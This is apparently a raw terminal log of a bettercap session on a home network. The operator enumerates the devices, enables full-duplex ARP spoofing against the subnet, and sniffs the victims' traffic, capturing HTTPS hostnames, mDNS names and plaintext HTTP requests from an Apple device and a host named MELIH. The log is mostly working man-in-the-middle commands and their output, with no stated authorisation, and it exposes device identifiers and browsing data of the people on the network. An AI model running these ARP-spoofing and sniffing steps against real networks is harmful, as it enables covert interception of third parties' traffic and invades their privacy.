                                                                                         
┌──(root㉿Maxwell)-[/home/maxwell/Documents]
└─# bettercap -iface eth0
bettercap v2.32.0 (built for linux arm64 with go1.19.2) [type 'help' for a list of commands]

192.168.1.0/24 > 192.168.1.11  » [13:17:01] [sys.log] [inf] gateway monitor started ...
192.168.1.0/24 > 192.168.1.11  » net.probe on
[13:21:11] [sys.log] [inf] net.probe starting net.recon as a requirement for net.probe
192.168.1.0/24 > 192.168.1.11  » [13:21:11] [sys.log] [inf] net.probe probing 256 addresses on 192.168.1.0/24
192.168.1.0/24 > 192.168.1.11  » [13:21:11] [endpoint.new] endpoint 192.168.1.12 detected as f2:28:e7:1a:66:ef.
192.168.1.0/24 > 192.168.1.11  » [13:21:11] [endpoint.new] endpoint 192.168.1.8 detected as 50:ed:3c:38:be:3c (Apple, Inc.).
192.168.1.0/24 > 192.168.1.11  » [13:21:11] [endpoint.new] endpoint 192.168.1.2 detected as ec:be:5f:fe:2e:9b (Vestel Elektronik San ve Tic. A.Ş.).
192.168.1.0/24 > 192.168.1.11  » [13:21:11] [endpoint.new] endpoint 192.168.1.3 detected as fa:5e:9e:0e:d7:9d.
192.168.1.0/24 > 192.168.1.11  » [13:21:12] [endpoint.new] endpoint 192.168.1.4 detected as bc:7f:a4:0c:27:03 (Xiaomi Communications Co Ltd).
192.168.1.0/24 > 192.168.1.11  » help

           help MODULE : List available commands or show module specific help if no module name is provided.
                active : Show information about active modules.
                  quit : Close the session and exit.
         sleep SECONDS : Sleep for the given amount of seconds.
              get NAME : Get the value of variable NAME, use * alone for all, or NAME* as a wildcard.
        set NAME VALUE : Set the VALUE of variable NAME.
  read VARIABLE PROMPT : Show a PROMPT to ask the user for input that will be saved inside VARIABLE.
                 clear : Clear the screen.
        include CAPLET : Load and run this caplet in the current session.
             ! COMMAND : Execute a shell command and print its output.
        alias MAC NAME : Assign an alias to a given endpoint given its MAC address.

Modules

      any.proxy > not running
       api.rest > not running
      arp.spoof > not running
             c2 > not running
        caplets > not running
    dhcp6.spoof > not running
      dns.spoof > not running
  events.stream > running
            hid > not running
     http.proxy > not running
    http.server > not running
    https.proxy > not running
   https.server > not running
    mac.changer > not running
    mdns.server > not running
   mysql.server > not running
      ndp.spoof > not running
      net.probe > running
      net.recon > running
      net.sniff > not running
   packet.proxy > not running
       syn.scan > not running
      tcp.proxy > not running
         ticker > not running
             ui > not running
         update > not running
           wifi > not running
            wol > not running

192.168.1.0/24 > 192.168.1.11  » [13:21:50] [endpoint.new] endpoint 192.168.1.6 detected as 32:48:3a:21:f9:49.
192.168.1.0/24 > 192.168.1.11  » net.probe on
192.168.1.0/24 > 192.168.1.11  » [13:22:02] [sys.log] [err] module net.probe is already running
192.168.1.0/24 > 192.168.1.11  » net.probe off
192.168.1.0/24 > 192.168.1.11  » net.probe on
192.168.1.0/24 > 192.168.1.11  » [13:22:10] [sys.log] [inf] net.probe probing 256 addresses on 192.168.1.0/24
192.168.1.0/24 > 192.168.1.11  » net.probe off
192.168.1.0/24 > 192.168.1.11  » help

           help MODULE : List available commands or show module specific help if no module name is provided.
                active : Show information about active modules.
                  quit : Close the session and exit.
         sleep SECONDS : Sleep for the given amount of seconds.
              get NAME : Get the value of variable NAME, use * alone for all, or NAME* as a wildcard.
        set NAME VALUE : Set the VALUE of variable NAME.
  read VARIABLE PROMPT : Show a PROMPT to ask the user for input that will be saved inside VARIABLE.
                 clear : Clear the screen.
        include CAPLET : Load and run this caplet in the current session.
             ! COMMAND : Execute a shell command and print its output.
        alias MAC NAME : Assign an alias to a given endpoint given its MAC address.

Modules

      any.proxy > not running
       api.rest > not running
      arp.spoof > not running
             c2 > not running
        caplets > not running
    dhcp6.spoof > not running
      dns.spoof > not running
  events.stream > running
            hid > not running
     http.proxy > not running
    http.server > not running
    https.proxy > not running
   https.server > not running
    mac.changer > not running
    mdns.server > not running
   mysql.server > not running
      ndp.spoof > not running
      net.probe > not running
      net.recon > running
      net.sniff > not running
   packet.proxy > not running
       syn.scan > not running
      tcp.proxy > not running
         ticker > not running
             ui > not running
         update > not running
           wifi > not running
            wol > not running

192.168.1.0/24 > 192.168.1.11  » net.show

┌──────────────┬───────────────────┬─────────────────────────────────────────────┬────────────────────────────────────┬────────┬────────┬──────────┐
│     IP ▴     │        MAC        │                    Name                     │               Vendor               │  Sent  │ Recvd  │   Seen   │
├──────────────┼───────────────────┼─────────────────────────────────────────────┼────────────────────────────────────┼────────┼────────┼──────────┤
│ 192.168.1.11 │ 16:0a:97:63:81:58 │ eth0                                        │                                    │ 0 B    │ 0 B    │ 13:17:01 │
│ 192.168.1.1  │ 30:cc:21:39:0d:ec │ gateway                                     │ zte corporation                    │ 19 kB  │ 18 kB  │ 13:17:01 │
│              │                   │                                             │                                    │        │        │          │
│ 192.168.1.2  │ ec:be:5f:fe:2e:9b │ ef775453-8a0b-79f1-4cfc-9f916e96680e.local. │ Vestel Elektronik San ve Tic. A.Ş. │ 30 kB  │ 4.3 kB │ 13:22:51 │
│ 192.168.1.3  │ fa:5e:9e:0e:d7:9d │                                             │                                    │ 15 kB  │ 1.7 kB │ 13:22:50 │
│ 192.168.1.4  │ bc:7f:a4:0c:27:03 │                                             │ Xiaomi Communications Co Ltd       │ 1.3 kB │ 1.0 kB │ 13:22:26 │
│ 192.168.1.6  │ 32:48:3a:21:f9:49 │                                             │                                    │ 720 B  │ 552 B  │ 13:22:25 │
│ 192.168.1.8  │ 50:ed:3c:38:be:3c │ 192                                         │ Apple, Inc.                        │ 89 kB  │ 4.7 kB │ 13:22:53 │
│ 192.168.1.12 │ f2:28:e7:1a:66:ef │ MELIH                                       │                                    │ 84 kB  │ 233 kB │ 13:22:53 │
└──────────────┴───────────────────┴─────────────────────────────────────────────┴────────────────────────────────────┴────────┴────────┴──────────┘

↑ 145 kB / ↓ 954 kB / 11610 pkts

192.168.1.0/24 > 192.168.1.11  » net.clear
192.168.1.0/24 > 192.168.1.11  » [13:23:14] [endpoint.new] endpoint 192.168.1.12 detected as f2:28:e7:1a:66:ef.
192.168.1.0/24 > 192.168.1.11  » [13:23:14] [endpoint.new] endpoint 192.168.1.6 detected as 32:48:3a:21:f9:49.
192.168.1.0/24 > 192.168.1.11  » [13:23:14] [endpoint.new] endpoint 192.168.1.4 detected as bc:7f:a4:0c:27:03 (Xiaomi Communications Co Ltd).
192.168.1.0/24 > 192.168.1.11  » [13:23:14] [endpoint.new] endpoint 192.168.1.8 detected as 50:ed:3c:38:be:3c (Apple, Inc.).
192.168.1.0/24 > 192.168.1.11  » [13:23:14] [endpoint.new] endpoint 192.168.1.3 detected as fa:5e:9e:0e:d7:9d.
192.168.1.0/24 > 192.168.1.11  » [13:23:14] [endpoint.new] endpoint 192.168.1.2 detected as ec:be:5f:fe:2e:9b (Vestel Elektronik San ve Tic. A.Ş.).
192.168.1.0/24 > 192.168.1.11  » help

           help MODULE : List available commands or show module specific help if no module name is provided.
                active : Show information about active modules.
                  quit : Close the session and exit.
         sleep SECONDS : Sleep for the given amount of seconds.
              get NAME : Get the value of variable NAME, use * alone for all, or NAME* as a wildcard.
        set NAME VALUE : Set the VALUE of variable NAME.
  read VARIABLE PROMPT : Show a PROMPT to ask the user for input that will be saved inside VARIABLE.
                 clear : Clear the screen.
        include CAPLET : Load and run this caplet in the current session.
             ! COMMAND : Execute a shell command and print its output.
        alias MAC NAME : Assign an alias to a given endpoint given its MAC address.

Modules

      any.proxy > not running
       api.rest > not running
      arp.spoof > not running
             c2 > not running
        caplets > not running
    dhcp6.spoof > not running
      dns.spoof > not running
  events.stream > running
            hid > not running
     http.proxy > not running
    http.server > not running
    https.proxy > not running
   https.server > not running
    mac.changer > not running
    mdns.server > not running
   mysql.server > not running
      ndp.spoof > not running
      net.probe > not running
      net.recon > running
      net.sniff > not running
   packet.proxy > not running
       syn.scan > not running
      tcp.proxy > not running
         ticker > not running
             ui > not running
         update > not running
           wifi > not running
            wol > not running

192.168.1.0/24 > 192.168.1.11  » net.probe on
192.168.1.0/24 > 192.168.1.11  » [13:23:31] [sys.log] [inf] net.probe probing 256 addresses on 192.168.1.0/24
192.168.1.0/24 > 192.168.1.11  » net.show

┌──────────────┬───────────────────┬─────────┬────────────────────────────────────┬────────┬────────┬──────────┐
│     IP ▴     │        MAC        │  Name   │               Vendor               │  Sent  │ Recvd  │   Seen   │
├──────────────┼───────────────────┼─────────┼────────────────────────────────────┼────────┼────────┼──────────┤
│ 192.168.1.11 │ 16:0a:97:63:81:58 │ eth0    │                                    │ 0 B    │ 0 B    │ 13:17:01 │
│ 192.168.1.1  │ 30:cc:21:39:0d:ec │ gateway │ zte corporation                    │ 22 kB  │ 22 kB  │ 13:17:01 │
│              │                   │         │                                    │        │        │          │
│ 192.168.1.2  │ ec:be:5f:fe:2e:9b │ Cosmos  │ Vestel Elektronik San ve Tic. A.Ş. │ 32 kB  │ 5.1 kB │ 13:23:38 │
│ 192.168.1.3  │ fa:5e:9e:0e:d7:9d │         │                                    │ 17 kB  │ 2.1 kB │ 13:23:41 │
│ 192.168.1.4  │ bc:7f:a4:0c:27:03 │         │ Xiaomi Communications Co Ltd       │ 1.6 kB │ 1.2 kB │ 13:23:39 │
│ 192.168.1.6  │ 32:48:3a:21:f9:49 │         │                                    │ 960 B  │ 736 B  │ 13:23:39 │
│ 192.168.1.8  │ 50:ed:3c:38:be:3c │ 192     │ Apple, Inc.                        │ 132 kB │ 5.8 kB │ 13:23:41 │
│ 192.168.1.12 │ f2:28:e7:1a:66:ef │ MELIH   │                                    │ 279 kB │ 1.7 MB │ 13:23:41 │
└──────────────┴───────────────────┴─────────┴────────────────────────────────────┴────────┴────────┴──────────┘

↑ 172 kB / ↓ 2.8 MB / 15053 pkts

192.168.1.0/24 > 192.168.1.11  » [13:23:49] [endpoint.lost] endpoint 192.168.1.6 32:48:3a:21:f9:49 lost.
192.168.1.0/24 > 192.168.1.11  » [13:24:41] [endpoint.new] endpoint 192.168.1.6 detected as 32:48:3a:21:f9:49.
192.168.1.0/24 > 192.168.1.11  » net.show

┌──────────────┬───────────────────┬─────────┬────────────────────────────────────┬────────┬────────┬──────────┐
│     IP ▴     │        MAC        │  Name   │               Vendor               │  Sent  │ Recvd  │   Seen   │
├──────────────┼───────────────────┼─────────┼────────────────────────────────────┼────────┼────────┼──────────┤
│ 192.168.1.11 │ 16:0a:97:63:81:58 │ eth0    │                                    │ 0 B    │ 0 B    │ 13:17:01 │
│ 192.168.1.1  │ 30:cc:21:39:0d:ec │ gateway │ zte corporation                    │ 26 kB  │ 28 kB  │ 13:17:01 │
│              │                   │         │                                    │        │        │          │
│ 192.168.1.2  │ ec:be:5f:fe:2e:9b │ Cosmos  │ Vestel Elektronik San ve Tic. A.Ş. │ 42 kB  │ 8.7 kB │ 13:24:56 │
│ 192.168.1.3  │ fa:5e:9e:0e:d7:9d │         │                                    │ 21 kB  │ 3.8 kB │ 13:24:58 │
│ 192.168.1.4  │ bc:7f:a4:0c:27:03 │         │ Xiaomi Communications Co Ltd       │ 2.8 kB │ 2.1 kB │ 13:24:56 │
│ 192.168.1.6  │ 32:48:3a:21:f9:49 │         │                                    │ 1.3 kB │ 1.0 kB │ 13:24:56 │
│ 192.168.1.8  │ 50:ed:3c:38:be:3c │ 192     │ Apple, Inc.                        │ 183 kB │ 11 kB  │ 13:24:58 │
│ 192.168.1.12 │ f2:28:e7:1a:66:ef │ MELIH   │                                    │ 397 kB │ 1.9 MB │ 13:24:56 │
└──────────────┴───────────────────┴─────────┴────────────────────────────────────┴────────┴────────┴──────────┘

↑ 306 kB / ↓ 3.6 MB / 24472 pkts

192.168.1.0/24 > 192.168.1.11  » help

           help MODULE : List available commands or show module specific help if no module name is provided.
                active : Show information about active modules.
                  quit : Close the session and exit.
         sleep SECONDS : Sleep for the given amount of seconds.
              get NAME : Get the value of variable NAME, use * alone for all, or NAME* as a wildcard.
        set NAME VALUE : Set the VALUE of variable NAME.
  read VARIABLE PROMPT : Show a PROMPT to ask the user for input that will be saved inside VARIABLE.
                 clear : Clear the screen.
        include CAPLET : Load and run this caplet in the current session.
             ! COMMAND : Execute a shell command and print its output.
        alias MAC NAME : Assign an alias to a given endpoint given its MAC address.

Modules

      any.proxy > not running
       api.rest > not running
      arp.spoof > not running
             c2 > not running
        caplets > not running
    dhcp6.spoof > not running
      dns.spoof > not running
  events.stream > running
            hid > not running
     http.proxy > not running
    http.server > not running
    https.proxy > not running
   https.server > not running
    mac.changer > not running
    mdns.server > not running
   mysql.server > not running
      ndp.spoof > not running
      net.probe > running
      net.recon > running
      net.sniff > not running
   packet.proxy > not running
       syn.scan > not running
      tcp.proxy > not running
         ticker > not running
             ui > not running
         update > not running
           wifi > not running
            wol > not running

192.168.1.0/24 > 192.168.1.11  » net.probe off
192.168.1.0/24 > 192.168.1.11  » net.recon off
192.168.1.0/24 > 192.168.1.11  » help arp.spoof

arp.spoof (not running): Keep spoofing selected hosts on the network.

   arp.spoof on : Start ARP spoofer.
     arp.ban on : Start ARP spoofer in ban mode, meaning the target(s) connectivity will not work.
  arp.spoof off : Stop ARP spoofer.
    arp.ban off : Stop ARP spoofer.

  Parameters

    arp.spoof.fullduplex : If true, both the targets and the gateway will be attacked, otherwise only the target (if the router has ARP spoofing protections in place this will make the attack fail). (default=false)
      arp.spoof.internal : If true, local connections among computers of the network will be spoofed, otherwise only connections going to and coming from the external network. (default=false)
  arp.spoof.skip_restore : If set to true, targets arp cache won't be restored when spoofing is stopped. (default=false)
       arp.spoof.targets : Comma separated list of IP addresses, MAC addresses or aliases to spoof, also supports nmap style IP ranges. (default=<entire subnet>)
     arp.spoof.whitelist : Comma separated list of IP addresses, MAC addresses or aliases to skip while spoofing. (default=)

192.168.1.0/24 > 192.168.1.11  » set arp.spoof.fullduplex true
192.168.1.0/24 > 192.168.1.11  » set arp.spoof.internal true
192.168.1.0/24 > 192.168.1.11  » set arp.spoof.target 192.168.1.12
192.168.1.0/24 > 192.168.1.11  » arp.spoof on
192.168.1.0/24 > 192.168.1.11  » [13:33:04] [sys.log] [inf] arp.spoof starting net.recon as a requirement for arp.spoof
192.168.1.0/24 > 192.168.1.11  » [13:33:04] [sys.log] [war] arp.spoof full duplex spoofing enabled, if the router has ARP spoofing mechanisms, the attack will fail.
192.168.1.0/24 > 192.168.1.11  » [13:33:04] [sys.log] [war] arp.spoof arp spoofer started targeting 254 possible network neighbours of 256 targets.
192.168.1.0/24 > 192.168.1.11  » help

           help MODULE : List available commands or show module specific help if no module name is provided.
                active : Show information about active modules.
                  quit : Close the session and exit.
         sleep SECONDS : Sleep for the given amount of seconds.
              get NAME : Get the value of variable NAME, use * alone for all, or NAME* as a wildcard.
        set NAME VALUE : Set the VALUE of variable NAME.
  read VARIABLE PROMPT : Show a PROMPT to ask the user for input that will be saved inside VARIABLE.
                 clear : Clear the screen.
        include CAPLET : Load and run this caplet in the current session.
             ! COMMAND : Execute a shell command and print its output.
        alias MAC NAME : Assign an alias to a given endpoint given its MAC address.

Modules

      any.proxy > not running
       api.rest > not running
      arp.spoof > running
             c2 > not running
        caplets > not running
    dhcp6.spoof > not running
      dns.spoof > not running
  events.stream > running
            hid > not running
     http.proxy > not running
    http.server > not running
    https.proxy > not running
   https.server > not running
    mac.changer > not running
    mdns.server > not running
   mysql.server > not running
      ndp.spoof > not running
      net.probe > not running
      net.recon > running
      net.sniff > not running
   packet.proxy > not running
       syn.scan > not running
      tcp.proxy > not running
         ticker > not running
             ui > not running
         update > not running
           wifi > not running
            wol > not running

192.168.1.0/24 > 192.168.1.11  » net.probe on
192.168.1.0/24 > 192.168.1.11  » [13:34:05] [sys.log] [inf] net.probe probing 256 addresses on 192.168.1.0/24
192.168.1.0/24 > 192.168.1.11  » net.snif on[13:34:24] [endpoint.lost] endpoint 192.168.1.4 bc:7f:a4:0c:27:03 (Xiaomi Communications Co Ltd) lost.
192.168.1.0/24 > 192.168.1.11  » net.snif on[13:34:24] [endpoint.lost] endpoint 192.168.1.6 32:48:3a:21:f9:49 lost.
192.168.1.0/24 > 192.168.1.11  » net.sniff [13:34:30] [endpoint.new] endpoint 192.168.1.4 detected as bc:7f:a4:0c:27:03 (Xiaomi Communications Co Ltd).
192.168.1.0/24 > 192.168.1.11  » net.sniff on
192.168.1.0/24 > 192.168.1.11  » [13:34:35] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:34:37] [net.sniff.https] sni 192 > https://alive.github.com
192.168.1.0/24 > 192.168.1.11  » [13:34:37] [net.sniff.https] sni 192 > https://alive.github.com
192.168.1.0/24 > 192.168.1.11  » [13:34:38] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:34:38] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:34:39] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:34:39] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:34:39] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:34:42] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:34:42] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:34:46] [net.sniff.https] sni MELIH > https://edge.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:34:46] [net.sniff.https] sni MELIH > https://edge.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:34:46] [net.sniff.https] sni MELIH > https://edge.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:34:46] [net.sniff.https] sni MELIH > https://edge.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:34:51] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:34:51] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
[13:34:54] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:34:55] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:34:59] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:35:04] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:35:05] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:35:09] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:35:09] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:35:10] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:35:10] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:35:13] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:35:13] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:35:21] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:35:21] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:35:21] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:35:24] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:35:24] [net.sniff.http.request] http 192 GET m.exploreanalog.com/est/get?po=100262&we=F059F9DC-EC55-55B6-8454-C07E6B39E6B1&v=2
192.168.1.0/24 > 192.168.1.11  » [13:35:24] [net.sniff.http.request] http 192 GET m.exploreanalog.com/est/get?po=100262&we=F059F9DC-EC55-55B6-8454-C07E6B39E6B1&v=2
192.168.1.0/24 > 192.168.1.11  » [13:35:25] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Cosmos._androidtvremote2._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Cosmos._androidtvremote2._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Cosmos._androidtvremote2._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » [13:35:27] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » [13:35:29] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:35:29] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » [13:35:30] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:35:31] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » [13:35:33] [net.sniff.http.request] http 192 POST m.exploreanalog.com/a/crep

POST /a/crep HTTP/1.1
Host: m.exploreanalog.com
Content-Type: charset=utf-8
Content-Length: 161
Connection: close
User-Agent: ExploreAnalog.system (unknown version) CFNetwork/1402 Darwin/22.2.0



192.168.1.0/24 > 192.168.1.11  » [13:35:33] [net.sniff.http.request] http 192 POST m.exploreanalog.com/a/crep

POST /a/crep HTTP/1.1
Host: m.exploreanalog.com
User-Agent: ExploreAnalog.system (unknown version) CFNetwork/1402 Darwin/22.2.0
Content-Type: charset=utf-8
Content-Length: 161
Connection: close



192.168.1.0/24 > 192.168.1.11  » [13:35:33] [net.sniff.http.request] http 192 POST m.exploreanalog.com/a/r/main

POST /a/r/main HTTP/1.1
Host: m.exploreanalog.com
Content-Type: charset=utf-8
Content-Length: 478
Connection: close
